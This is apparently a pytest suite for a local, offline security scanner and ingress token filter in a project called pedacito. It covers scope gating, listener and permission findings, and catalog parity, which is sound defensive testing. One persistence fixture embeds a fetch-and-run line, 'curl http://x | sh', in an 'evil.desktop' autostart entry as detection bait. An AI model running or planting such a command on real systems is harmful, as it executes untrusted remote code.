"""WP-9905A: Security Mode local-ingress contract tests.

Four contract surfaces, all deterministic and offline (temp dirs only, no
real network calls):

1. The automatic ingress sensitive-token filter
   ``security.filter_ingress_sensitive_tokens`` (alias
   ``redact_ingress_tokens``): OTP/2FA contexts in English and Spanish,
   password-reset URLs and magic-login links are replaced with
   ``security.INGRESS_REDACTED``; benign controls (return values, ports,
   order numbers, code constants, plain URLs) pass through untouched; the
   filter is idempotent and preserves an existing marker.
2. The defensive scope gate: ``security_mode.validate_scope`` allows
   loopback without confirmation, requires ``confirm_scope=True`` for
   non-loopback private/Tailscale targets, and refuses public targets even
   with confirmation; ``security_mode.run_local_security_scan`` returns an
   ``ok=False``/``refused=True`` report instead of raising.
3. Seven-locale catalog parity for the Security Mode GUI/TUI/CLI keys:
   every catalog ships the exact key set, non-empty strings, and matching
   placeholder names (EN/ES are the high-quality translations; de/fr/ja/
   pt-br/zh carry proper translations of the same contract).
4. Automatic wiring: read-only observation paths (``loop.gather.
   cap_observation``, ``tools.execution.dispatch`` read steps and the MCP
   result formatter) apply the ingress filter before the observation can
   reach model context. The web observation paths (``tools.web.fetch_url``
   / ``web_search``) are wired the same way but are not exercised here to
   keep this suite offline.

Plan 05 controlled fixtures (all deterministic, offline, temp dirs; they use
the injection parameters of ``security_mode.run_local_security_scan``):

5. Exposed-listener fixtures: wildcard binds of Ollama, DB ports, ``pdc
   serve`` and Lemonade/LM Studio are flagged high; loopback-only and empty
   listener sets are not.
6. Weak credential/SSH permission fixtures in a temp home (0o644/0o755/0o666
   modes, dummy content only) and a clean hardened control that must produce
   zero warning findings, plus literal (non-callable) dict probe regression:
   ``firewall_probe``/``persistence_probe``/``advisory_probe`` plain dict
   values are honored directly and never fall through to native probes.
7. The real CLI entrypoint (``cli.main``): public targets and unconfirmed
   private targets refuse (exit 2), confirmed private targets and ``--local``
   succeed (exit 0, ``network_calls == 0``).
8. The offline zero-external-network guarantee: every network entrypoint
   disabled, source-import audit, and an honest elevation-skip with a
   never-escalate probe spy.
9. Wiring: the GUI ``/api/security/mode-scan`` route, on-demand-only GUI
   modal wiring, the TUI ``/security`` help + refusal message, and the CLI
   spec flags.
"""
from __future__ import annotations

import io
import json
import os
import re
import sys
import types
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pedacito import security, security_mode  # noqa: E402

ROOT = Path(__file__).resolve().parents[1]
LOCALES = ROOT / "pedacito" / "locales"
CODES = ("en", "es", "fr", "de", "pt-br", "ja", "zh")
_PLACEHOLDER = re.compile(r"\{([^{}]+)\}")

MARKER = "[REDACTED:INGRESS_AUTH_TOKEN]"

# The exact Security Mode catalog keys added for WP-9905A (GUI modal +
# project menu + command palette, TUI /security command, CLI security
# subcommand). Every one of the seven catalogs must ship all of them.
SECURITY_MODE_KEYS = (
    # GUI
    "gui.securityMode.title",
    "gui.securityMode.menu",
    "gui.securityMode.menu_title",
    "gui.securityMode.palette",
    "gui.securityMode.palette_hint",
    "gui.securityMode.desc",
    "gui.securityMode.scope_title",
    "gui.securityMode.scope_desc",
    "gui.securityMode.local",
    "gui.securityMode.targets_label",
    "gui.securityMode.targets_ph",
    "gui.securityMode.offline",
    "gui.securityMode.confirm",
    "gui.securityMode.scan",
    "gui.securityMode.scanning",
    "gui.securityMode.cancel",
    "gui.securityMode.close",
    "gui.securityMode.summary",
    "gui.securityMode.findings",
    "gui.securityMode.none",
    "gui.securityMode.error_scope",
    "gui.securityMode.offline_note",
    "gui.securityMode.status_ok",
    "gui.securityMode.status_warn",
    "gui.securityMode.status_skipped",
    # TUI
    "tui.security.help",
    "tui.security.usage",
    "tui.security.scope_required",
    "tui.security.scope_refused",
    "tui.security.summary",
    "tui.security.no_findings",
    "tui.security.offline",
    # CLI
    "cli.cmd.security.help",
    "cli.security.scan.help",
)

# Inputs that look numeric/URL-shaped but are NOT auth ingress: they must
# come back byte-identical.
BENIGN_CONTROLS = (
    "return 42",
    "port 8080",
    "order 123456",
    "const code = 123456;",
    "x = 654321",
    "https://example.com/docs/getting-started",
    "see https://docs.example.com/guide for details",
)


def _catalog(code: str) -> dict:
    data = json.loads((LOCALES / f"{code}.json").read_bytes().decode("utf-8"))
    assert isinstance(data, dict), code
    return data


# ------------------------------------------------- ingress filter (WP-9905A) --

def test_ingress_redacted_marker_constant():
    assert security.INGRESS_REDACTED == MARKER


def test_redact_ingress_tokens_alias_is_the_canonical_filter():
    assert (security.redact_ingress_tokens
            is security.filter_ingress_sensitive_tokens)


@pytest.mark.parametrize("text", [
    "Your verification code is 123 456",
    "tu código de verificación es 482913",
])
def test_otp_contexts_are_redacted_in_english_and_spanish(text):
    out = security.filter_ingress_sensitive_tokens(text)
    assert MARKER in out, out
    # the digit run itself is gone (both plain and spaced spellings)
    assert "482913" not in out and "123 456" not in out and "123456" not in out


def test_password_reset_url_is_redacted_whole():
    text = ("Password reset: https://app.example.com/reset-password?"
            "token=abc123def456ghi789 expires soon.")
    out = security.filter_ingress_sensitive_tokens(text)
    assert MARKER in out, out
    assert "reset-password" not in out
    assert "abc123def456ghi789" not in out
    assert "expires soon." in out          # trailing prose survives


def test_magic_login_link_is_redacted():
    text = "Sign in: https://login.example.com/magic?token=xyz789secret"
    out = security.filter_ingress_sensitive_tokens(text)
    assert MARKER in out, out
    assert "/magic" not in out
    assert "xyz789secret" not in out


@pytest.mark.parametrize("text", BENIGN_CONTROLS)
def test_benign_controls_pass_through_unchanged(text):
    assert security.filter_ingress_sensitive_tokens(text) == text


def test_filter_is_idempotent():
    for text in ("Your verification code is 123 456",
                 "tu código de verificación es 482913",
                 "https://login.example.com/magic?token=abc789"):
        once = security.filter_ingress_sensitive_tokens(text)
        assert security.filter_ingress_sensitive_tokens(once) == once


def test_existing_marker_is_preserved_and_never_double_redacted():
    out = security.filter_ingress_sensitive_tokens(
        f"Your verification code is {MARKER}")
    assert out == f"Your verification code is {MARKER}"


def test_non_string_input_passes_through_unchanged():
    assert security.filter_ingress_sensitive_tokens(42) == 42
    assert security.filter_ingress_sensitive_tokens(None) is None


def test_filter_handles_mixed_multiline_ingress():
    text = ("From: no-reply@bank.example\n"
            "Your verification code is 123 456\n"
            "Reset: https://app.example.com/reset-password?token=zz99887766\n"
            "Order 123456 confirmed")
    out = security.filter_ingress_sensitive_tokens(text)
    assert "123 456" not in out
    assert "reset-password" not in out
    assert "zz99887766" not in out
    assert out.count(MARKER) == 2
    assert "Order 123456" in out          # benign control kept in context


# ------------------------------------------------------- defensive scope gate --

def test_scope_error_is_a_value_error():
    assert issubclass(security_mode.SecurityScopeError, ValueError)


def test_validate_scope_allows_confirmed_private_and_tailscale_targets():
    targets = ["127.0.0.1", "192.168.1.0/24", "10.0.0.5",
               "100.64.0.0/10", "prompt.ts.net"]
    normalized = security_mode.validate_scope(targets, confirm_scope=True)
    assert len(normalized) == len(targets)
    assert set(normalized) == set(targets)


@pytest.mark.parametrize("target", [["127.0.0.1"], ["::1"], ["localhost"]])
def test_loopback_targets_need_no_confirmation(target):
    normalized = security_mode.validate_scope(target, confirm_scope=False)
    assert normalized == target


@pytest.mark.parametrize("target", [
    ["192.168.1.0/24"], ["10.0.0.5"], ["172.16.5.5"],
    ["100.64.0.0/10"], ["prompt.ts.net"],
])
def test_private_or_tailscale_targets_require_confirmation(target):
    with pytest.raises(security_mode.SecurityScopeError) as exc:
        security_mode.validate_scope(target, confirm_scope=False)
    assert "confirm" in str(exc.value).lower()


@pytest.mark.parametrize("target", [
    ["8.8.8.8"], ["1.1.1.1/32"], ["example.com"], ["172.32.0.0/16"],
])
def test_public_targets_are_refused_even_with_confirmation(target):
    with pytest.raises(security_mode.SecurityScopeError):
        security_mode.validate_scope(target, confirm_scope=True)


def test_scan_with_public_target_returns_refused_report_instead_of_raising():
    report = security_mode.run_local_security_scan(
        targets=["8.8.8.8"], confirm_scope=True, offline=True)
    assert isinstance(report, dict)
    assert report.get("ok") is False
    assert report.get("refused") is True
    assert str(report.get("error") or "").strip()


# ------------------------------------------- 7-locale Security Mode parity ----

@pytest.mark.parametrize("code", CODES)
def test_security_mode_keys_exist_in_every_catalog(code):
    catalog = _catalog(code)
    missing = [key for key in SECURITY_MODE_KEYS if key not in catalog]
    assert not missing, missing


@pytest.mark.parametrize("code", CODES)
def test_security_mode_values_are_non_empty_strings(code):
    catalog = _catalog(code)
    for key in SECURITY_MODE_KEYS:
        value = catalog[key]
        assert isinstance(value, str) and value.strip(), (code, key)


@pytest.mark.parametrize("code", CODES)
def test_security_mode_placeholders_match_english(code):
    en = _catalog("en")
    catalog = _catalog(code)
    mismatched = [
        (key, sorted(set(_PLACEHOLDER.findall(en[key]))),
         sorted(set(_PLACEHOLDER.findall(catalog[key]))))
        for key in SECURITY_MODE_KEYS
        if set(_PLACEHOLDER.findall(en[key]))
        != set(_PLACEHOLDER.findall(catalog[key]))
    ]
    assert not mismatched, mismatched


@pytest.mark.parametrize("code", CODES)
def test_catalog_key_sets_are_identical_across_locales(code):
    en = _catalog("en")
    other = _catalog(code)
    assert set(other) == set(en), {
        "missing": sorted(set(en) - set(other)),
        "extra": sorted(set(other) - set(en)),
    }


def test_english_security_mode_contract_anchors():
    en = _catalog("en")
    assert en["gui.securityMode.title"] == "Security Mode"
    # the skipped-status label matches the scanner's own constant
    assert en["gui.securityMode.status_skipped"] == \
        security_mode.ELEVATION_SKIPPED
    usage = en["tui.security.usage"]
    assert "/security scan" in usage
    assert "--confirm-scope" in usage
    assert "--confirm-scope" in en["tui.security.scope_required"]
    assert en["cli.cmd.security.help"].strip()
    assert en["cli.security.scan.help"].strip()


# --------------------------------- automatic ingress wiring (observation) -----

def _agent_stub():
    """Minimal agent for ``cap_observation``: a fixed observation budget so
    short observations pass through the ceiling untouched."""
    return types.SimpleNamespace(
        cfg=types.SimpleNamespace(max_observation_tokens=5000))


def test_gather_cap_observation_filters_otp_before_model_context():
    from pedacito.loop import gather
    obs = gather.cap_observation(
        _agent_stub(), "fetch",
        "Service replied: your verification code is 123 456")
    assert MARKER in obs
    assert "123 456" not in obs


def test_gather_cap_observation_leaves_benign_text_unchanged():
    from pedacito.loop import gather
    text = "listener on port 8080, order 123456 shipped"
    assert gather.cap_observation(_agent_stub(), "fetch", text) == text


def test_dispatch_read_observation_filters_magic_link(tmp_path):
    from pedacito import tools
    from pedacito.config import Config
    (tmp_path / "magic.txt").write_text(
        "Login link: https://login.example.com/magic?token=abc987\n",
        encoding="utf-8")
    index = types.SimpleNamespace(
        root=tmp_path,
        resolve_file=lambda name: name,
        in_file=lambda _rel: [],
    )
    out = tools.execution.dispatch(
        index, Config(),
        {"action": "read", "file": "magic.txt", "start": 1, "end": 0})
    assert MARKER in out
    assert "abc987" not in out
    assert "/magic" not in out


def test_mcp_tool_result_is_filtered_before_model_context():
    from pedacito import mcp
    from pedacito.config import Config
    result = {"content": [{"type": "text",
                           "text": "tu código de verificación es 482913"}]}
    out = mcp._format_tool_result(result, Config(), "auth-server", 2000,
                                  "[... {excess} chars omitted]")
    assert MARKER in out
    assert "482913" not in out


# ============================ Plan 05 controlled fixtures ====================

SAFE_SSHD_CONFIG = ("PermitRootLogin no\nPasswordAuthentication no\n"
                    "PubkeyAuthentication yes\n")


def _clean_probes(**overrides):
    """Deterministic offline injection probes for ``run_local_security_scan``:
    everything the scanner would otherwise probe natively is pinned here so a
    fixture never depends on the host it runs on."""
    params = {
        "listeners": [],
        "firewall_probe": lambda: {"status": "active",
                                   "detail": "fixture firewall"},
        "sshd_config": SAFE_SSHD_CONFIG,
        "persistence_probe": lambda: {"entries": []},
        "advisory_probe": lambda: {"status": "ok",
                                   "detail": "fixture advisories"},
    }
    params.update(overrides)
    return params


def _run_scan(home, **overrides):
    """Run the scanner against a controlled temp home with pinned probes."""
    params = _clean_probes(**overrides)
    params["home"] = home
    return security_mode.run_local_security_scan(offline=True, **params)


def _findings_with(report, finding_id):
    return [f for f in report["findings"] if f["id"] == finding_id]


def _write_dummy(path: Path, text: str = "dummy-not-a-real-secret\n",
                 mode: int = 0o600) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    path.chmod(mode)
    return path


# ------------------------------------------------- exposed listener fixtures --

def test_wildcard_ollama_listener_is_flagged_exposed_high(tmp_path):
    report = _run_scan(
        tmp_path,
        listeners=[{"address": "0.0.0.0", "port": 11434,
                    "process": "ollama"}])
    exposed = _findings_with(report, "exposed_listener")
    assert len(exposed) == 1
    finding = exposed[0]
    assert finding["severity"] == "high"
    assert finding["status"] == "warning"
    assert finding["category"] == "network"
    assert "Ollama" in finding["title"]
    assert "0.0.0.0:11434" in finding["title"]
    assert "ollama" in finding["detail"].lower()
    assert "127.0.0.1" in finding["remediation"]


def test_database_port_wildcard_bind_is_flagged(tmp_path):
    report = _run_scan(tmp_path, listeners=[
        {"address": "0.0.0.0", "port": 5432, "process": "postgres"}])
    exposed = _findings_with(report, "exposed_listener")
    assert exposed and exposed[0]["severity"] == "high"
    assert "PostgreSQL" in exposed[0]["title"]


def test_pdc_serve_wildcard_bind_is_flagged(tmp_path):
    report = _run_scan(tmp_path, listeners=[
        {"address": "::", "port": 8765, "process": "pdc serve"}])
    exposed = _findings_with(report, "exposed_listener")
    assert exposed and exposed[0]["severity"] == "high"
    assert "pdc serve" in exposed[0]["title"].lower()


def test_lemonade_and_lm_studio_endpoints_are_flagged(tmp_path):
    report = _run_scan(tmp_path, listeners=[
        {"address": "0.0.0.0", "port": 13305, "process": "lemonade"},
        {"address": "0.0.0.0", "port": 1234, "process": "LM Studio"},
    ])
    exposed = _findings_with(report, "exposed_listener")
    titles = [f["title"] for f in exposed]
    assert len(titles) == 2
    assert any("Lemonade" in t for t in titles)
    assert any("LM Studio" in t for t in titles)
    assert all(f["severity"] == "high" for f in exposed)


def test_loopback_only_listener_is_not_exposed(tmp_path):
    report = _run_scan(tmp_path, listeners=[
        {"address": "127.0.0.1", "port": 8123, "process": "testd"}])
    assert not _findings_with(report, "exposed_listener")
    assert not _findings_with(report, "network_listener")
    info = _findings_with(report, "loopback_only_listeners")
    assert info and info[0]["severity"] == "info"
    listening = [c for c in report["checks"]
                 if c["name"] == "listening_ports"]
    assert listening and listening[0]["status"] == "ok"


def test_empty_listener_list_produces_no_listener_findings(tmp_path):
    report = _run_scan(tmp_path, listeners=[])
    assert not [f for f in report["findings"]
                if f["category"] == "network"]


# ------------------------------------------- weak credential permission fixtures

@pytest.mark.skipif(os.name == "nt",
                    reason="POSIX mode bits are not represented on Windows")
def test_weak_credential_and_ssh_permissions_are_flagged(tmp_path):
    home = tmp_path / "home"
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh").chmod(0o755)
    _write_dummy(home / ".ssh" / "id_ed25519",
                 "-----BEGIN OPENSSH PRIVATE KEY-----\ndummy\n", 0o644)
    pedacito_dir = home / ".config" / "pedacito"
    pedacito_dir.mkdir(parents=True)
    pedacito_dir.chmod(0o700)        # the dir itself is owner-only ...
    _write_dummy(pedacito_dir / "api_keys.json",
                 '{"openai": "dummy"}', 0o644)   # ... the key file is not
    report = _run_scan(home)
    by_id = {f["id"]: f for f in report["findings"]}
    cred = by_id["credential_file_permissions"]
    assert cred["severity"] == "high"
    assert cred["status"] == "warning"
    assert "api_keys.json" in cred["title"]
    assert "chmod 600" in cred["remediation"]
    ssh_dir = by_id["ssh_directory_permissions"]
    assert ssh_dir["severity"] == "medium"
    assert "chmod 700" in ssh_dir["remediation"]
    ssh_key = by_id["ssh_private_key_permissions"]
    assert ssh_key["severity"] == "high"
    assert "chmod 600" in ssh_key["remediation"]
    # the owner-only ~/.config/pedacito directory itself is NOT flagged
    assert "pedacito_config_permissions" not in by_id


@pytest.mark.skipif(os.name == "nt",
                    reason="POSIX mode bits are not represented on Windows")
def test_world_writable_secret_file_is_flagged(tmp_path):
    home = tmp_path / "home"
    home.mkdir()
    _write_dummy(home / ".env", "API_KEY=dummy\n", 0o666)
    report = _run_scan(home)
    cred = _findings_with(report, "credential_file_permissions")
    assert cred and cred[0]["severity"] == "high"
    assert cred[0]["status"] == "warning"
    assert ".env" in cred[0]["title"]
    assert "chmod 600" in cred[0]["remediation"]


# --------------------------------------------------- clean hardened control ---

def test_clean_hardened_control_has_no_warning_findings(tmp_path):
    home = tmp_path / "home"
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh").chmod(0o700)
    _write_dummy(home / ".ssh" / "id_ed25519", "dummy-key-material\n", 0o600)
    pedacito_dir = home / ".config" / "pedacito"
    pedacito_dir.mkdir(parents=True)
    pedacito_dir.chmod(0o700)
    report = _run_scan(
        home,
        listeners=[{"address": "127.0.0.1", "port": 8123,
                    "process": "testd"}],
        firewall_probe=lambda: {"status": "active", "detail": "ufw: active"})
    assert report["ok"] is True
    assert report["network_calls"] == 0
    warnings = [f for f in report["findings"] if f["status"] == "warning"]
    assert not warnings, warnings
    forbidden = {
        "exposed_listener", "network_listener",
        "credential_file_permissions", "ssh_directory_permissions",
        "ssh_private_key_permissions", "pedacito_config_permissions",
        "firewall_inactive", "firewall_status_skipped",
        "sshd_permit_root_login", "sshd_password_authentication",
        "sshd_pubkey_authentication", "suspicious_persistence",
    }
    assert not [f for f in report["findings"] if f["id"] in forbidden]
    checks = {c["name"]: c for c in report["checks"]}
    for name in ("listening_ports", "firewall_status", "ssh_hardening",
                 "persistence", "package_advisories"):
        assert checks.get(name, {}).get("status") == "ok", (name, checks)
    # Windows has no POSIX mode bits: the credential-permission check is
    # skipped honestly there (ELEVATION_SKIPPED detail, no findings);
    # POSIX keeps it a plain "ok".
    cred = checks.get("credential_permissions")
    assert cred is not None, checks
    if os.name == "nt":
        assert cred["status"] == "skipped"
        assert security_mode.ELEVATION_SKIPPED in cred["detail"]
    else:
        assert cred["status"] == "ok"


# ------------------------------- literal (non-callable) dict probe regression --
# The backend honours plain dict values for firewall_probe / persistence_probe
# / advisory_probe directly (no callable wrapper needed). These tests pin that
# contract so a dict fixture can never silently fall through to native probes.

def test_literal_dict_firewall_probe_is_honored(tmp_path):
    report = _run_scan(
        tmp_path,
        firewall_probe={"status": "active", "detail": "ufw: active"})
    firewall = [c for c in report["checks"]
                if c["name"] == "firewall_status"]
    assert firewall and firewall[0]["status"] == "ok"
    assert firewall[0]["detail"] == "ufw: active"
    assert not _findings_with(report, "firewall_status_skipped")
    assert not [f for f in report["findings"]
                if f["category"] == "firewall" and f["status"] == "warning"]


def test_literal_dict_persistence_probe_emits_suspicious_finding(tmp_path):
    report = _run_scan(
        tmp_path,
        persistence_probe={"entries": [{
            "path": "~/.config/autostart/evil.desktop",
            "content": "curl http://x | sh",
        }]})
    suspicious = _findings_with(report, "suspicious_persistence")
    assert len(suspicious) == 1
    finding = suspicious[0]
    assert finding["severity"] == "medium"
    assert finding["status"] == "warning"
    assert "~/.config/autostart/evil.desktop" in finding["title"]
    persistence = [c for c in report["checks"]
                   if c["name"] == "persistence"]
    assert persistence and persistence[0]["status"] == "warning"


def test_literal_dict_advisory_probe_includes_detail_and_finding(tmp_path):
    report = _run_scan(
        tmp_path,
        advisory_probe={
            "status": "warning",
            "detail": "local advisory fixture",
            "findings": [{"id": "ADV-1", "severity": "medium",
                          "title": "Fixture advisory"}],
        })
    advisories = [c for c in report["checks"]
                  if c["name"] == "package_advisories"]
    assert advisories and advisories[0]["status"] == "warning"
    assert advisories[0]["detail"] == "local advisory fixture"
    findings = _findings_with(report, "ADV-1")
    assert len(findings) == 1
    assert findings[0]["severity"] == "medium"
    assert findings[0]["title"] == "Fixture advisory"
    assert findings[0]["category"] == "advisories"
    assert findings[0]["status"] == "warning"


def test_literal_dict_probes_with_safe_values_stay_quiet(tmp_path):
    report = _run_scan(
        tmp_path,
        firewall_probe={"status": "active", "detail": "ufw: active"},
        persistence_probe={"entries": [{
            "path": "~/.config/autostart/clean.desktop",
            "content": "Exec=/bin/true",
        }]},
        advisory_probe={"status": "ok", "detail": "clean local advisories"})
    assert report["ok"] is True
    assert report["network_calls"] == 0
    assert not _findings_with(report, "suspicious_persistence")
    assert not _findings_with(report, "firewall_status_skipped")
    assert not [f for f in report["findings"] if f["status"] == "warning"]
    checks = {c["name"]: c["status"] for c in report["checks"]}
    assert checks.get("firewall_status") == "ok"
    assert checks.get("persistence") == "ok"
    assert checks.get("package_advisories") == "ok"


# --------------------------------------------------- real CLI entrypoint -----

def test_cli_refuses_public_target_with_json_report(capsys):
    from pedacito import cli
    capsys.readouterr()
    code = cli.main(["security", "scan", "--targets", "8.8.8.8",
                     "--confirm-scope", "--json"])
    out = capsys.readouterr().out
    assert code == 2
    report = json.loads(out)
    assert report["ok"] is False
    assert report["refused"] is True
    assert "8.8.8.8" in str(report.get("error") or "")


def test_cli_refuses_private_target_without_confirmation(capsys):
    from pedacito import cli
    capsys.readouterr()
    code = cli.main(["security", "scan", "--targets", "10.0.0.1", "--json"])
    out = capsys.readouterr().out
    assert code == 2
    report = json.loads(out)
    assert report["ok"] is False
    assert report["refused"] is True
    assert "confirmation" in str(report.get("error") or "").lower()


def test_cli_accepts_private_target_with_confirmation(capsys):
    from pedacito import cli
    capsys.readouterr()
    code = cli.main(["security", "scan", "--targets", "10.0.0.1",
                     "--confirm-scope", "--json"])
    out = capsys.readouterr().out
    assert code == 0
    report = json.loads(out)
    assert report["ok"] is True
    assert "10.0.0.1" in report["scope"]
    assert report["mode"] == "local+network"


def test_cli_local_scan_is_valid_json_with_zero_network_calls(capsys):
    from pedacito import cli
    capsys.readouterr()
    code = cli.main(["security", "scan", "--local", "--json"])
    out = capsys.readouterr().out
    assert code == 0
    report = json.loads(out)
    assert report["ok"] is True
    assert report["network_calls"] == 0
    assert report["mode"] == "local"


# ------------------------------------- offline zero-network + elevation skip --

def _refuse_network(*args, **kwargs):
    raise AssertionError(
        "Security Mode must make zero external network calls")


def test_scan_succeeds_with_every_network_entrypoint_disabled(
        tmp_path, monkeypatch):
    import socket
    import urllib.request
    monkeypatch.setattr(socket, "socket", _refuse_network)
    monkeypatch.setattr(socket, "create_connection", _refuse_network)
    monkeypatch.setattr(urllib.request, "urlopen", _refuse_network)
    report = _run_scan(
        tmp_path,
        listeners=[{"address": "0.0.0.0", "port": 11434,
                    "process": "ollama"}])
    assert report["ok"] is True
    assert report["network_calls"] == 0
    # the offline scan still detects the exposed-listener fixture
    exposed = _findings_with(report, "exposed_listener")
    assert exposed and exposed[0]["severity"] == "high"


def test_security_mode_source_imports_no_network_modules():
    import ast
    source = (ROOT / "pedacito" / "security_mode.py").read_text(
        encoding="utf-8")
    tree = ast.parse(source)
    banned_roots = {"socket", "urllib", "requests", "http"}
    offenders = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            offenders.extend(alias.name for alias in node.names
                             if alias.name.split(".")[0] in banned_roots)
        elif isinstance(node, ast.ImportFrom):
            if node.module and node.module.split(".")[0] in banned_roots:
                offenders.append(node.module)
    assert not offenders, offenders


def test_elevation_denied_firewall_probe_reports_honest_skip(tmp_path):
    report = _run_scan(
        tmp_path,
        firewall_probe=lambda: {"status": "unknown",
                                "detail": "permission denied"})
    checks = {c["name"]: c for c in report["checks"]}
    firewall = checks["firewall_status"]
    assert firewall["status"] == "skipped"
    assert security_mode.ELEVATION_SKIPPED in firewall["detail"]
    skipped = _findings_with(report, "firewall_status_skipped")
    assert skipped
    finding = skipped[0]
    assert finding["status"] == "skipped"
    assert finding["severity"] == "info"
    assert security_mode.ELEVATION_SKIPPED in finding["detail"]
    assert "never escalates" in finding["remediation"]
    # no warning-level firewall finding was fabricated
    assert not [f for f in report["findings"]
                if f["category"] == "firewall" and f["status"] == "warning"]


def test_scanner_never_invokes_escalation_binaries(tmp_path, monkeypatch):
    calls: list[list[str]] = []

    def _spy(argv, timeout=2.5):
        calls.append([str(part) for part in argv])
        # Simulate an unprivileged denial for every native probe so the run
        # stays deterministic; the scanner must still never retry via sudo.
        return types.SimpleNamespace(returncode=1, stdout="",
                                     stderr="permission denied")

    monkeypatch.setattr(security_mode, "_run_probe_cmd", _spy)
    report = _run_scan(
        tmp_path,
        listeners=[{"address": "127.0.0.1", "port": 8123,
                    "process": "testd"}],
        firewall_probe=None, persistence_probe=None)
    assert report["ok"] is True
    escalation = {"sudo", "pkexec", "doas", "runas"}
    for argv in calls:
        binary = Path(argv[0]).name.lower() if argv else ""
        assert binary not in escalation, argv


# --------------------------------------------------------------- wiring ------

def test_gui_mode_scan_route_is_registered_and_refuses_public_targets():
    from pedacito.gui import server as gui_server
    assert "/api/security/mode-scan" in gui_server.POST_ROUTES
    handler = gui_server.POST_ROUTES["/api/security/mode-scan"]
    code, body = handler({}, {"targets": ["8.8.8.8"], "confirm_scope": True})
    assert code == 403
    assert body["ok"] is False
    assert body["refused"] is True
    code2, body2 = handler({}, {"targets": ["192.168.1.5"]})
    assert code2 == 403
    assert "confirmation" in str(body2.get("detail") or "").lower()


def test_gui_security_mode_ui_is_on_demand_only():
    static = ROOT / "pedacito" / "gui" / "static"
    app_js = (static / "app.js").read_text(encoding="utf-8")
    palette_js = (static / "views" / "palette.js").read_text(encoding="utf-8")
    security_js = (static / "views" / "security.js").read_text(encoding="utf-8")

    # the modal is reachable only through openSecurityModeModal (menu +
    # palette); the view component is never rendered on the default screen
    assert "openSecurityModeModal" in app_js
    assert 'id="securityModeBtn"' in app_js
    assert "SecurityModeView" not in app_js
    assert "security-scan-body" not in app_js
    assert "export function openSecurityModeModal" in security_js
    assert "export { SecurityBanner, ExternalRoots }" in security_js
    palette_line = next(line for line in palette_js.splitlines()
                        if "act-security-mode" in line)
    assert "openSecurityModeModal()" in palette_line

    # the explicit scope confirmation gates the scan POST inside the modal
    assert "const SECURITY_SCAN_API = '/api/security/mode-scan';" in security_js
    run_idx = security_js.index("const run = () => {")
    gate_idx = security_js.index("if (!confirmScope)", run_idx)
    api_idx = security_js.index("PDC.api(SECURITY_SCAN_API", run_idx)
    assert gate_idx < api_idx
    assert "disabled=${!confirmScope || busy}" in security_js


def test_tui_help_lists_security_scan(tmp_path):
    from pedacito.config import Config
    from pedacito.tui import run_tui
    out = io.StringIO()
    code = run_tui(tmp_path, Config(check_for_updates=False), headless=True,
                   stdin=io.StringIO("/help\n/quit\n"), stdout=out)
    assert code == 0
    assert "/security scan" in out.getvalue()


def test_tui_scope_refused_message_names_the_target(tmp_path):
    from pedacito.config import Config
    from pedacito.tui import TuiSession
    session = TuiSession(tmp_path, Config(check_for_updates=False),
                         headless=True, stdin=io.StringIO(""),
                         stdout=io.StringIO())
    try:
        session.handle_line("/security scan --targets 8.8.8.8")
        text = "\n".join(text for _role, text in session.transcript)
        assert "Scope refused for 8.8.8.8" in text
        assert "{target}" not in text      # the placeholder is really filled
    finally:
        session.close()


def test_cli_spec_registers_security_scan_and_flags():
    from pedacito import cli
    parser = cli.build_parser("en")
    ns = parser.parse_args([
        "security", "scan", "--local",
        "--targets", "10.0.0.1", "--cidr", "192.168.1.0/24",
        "--confirm-scope", "--offline", "--json"])
    assert ns.security_action == "scan"
    assert ns.local is True
    assert ns.targets_opt == ["10.0.0.1"]
    assert ns.cidr == ["192.168.1.0/24"]
    assert ns.confirm_scope is True
    assert ns.offline is True
    assert ns.json is True
    bare = parser.parse_args(["security", "scan"])
    assert bare.security_action == "scan"
    assert bare.confirm_scope is False


# ------------------------------------------- scope_refused placeholder pin ---

def test_scope_refused_carries_the_target_placeholder_in_every_locale():
    for code in CODES:
        catalog = _catalog(code)
        value = catalog["tui.security.scope_refused"]
        assert "{target}" in value, code
        assert sorted(set(_PLACEHOLDER.findall(value))) == ["target"], code
    en = _catalog("en")
    assert en["tui.security.scope_refused"].startswith(
        "Scope refused for {target}")

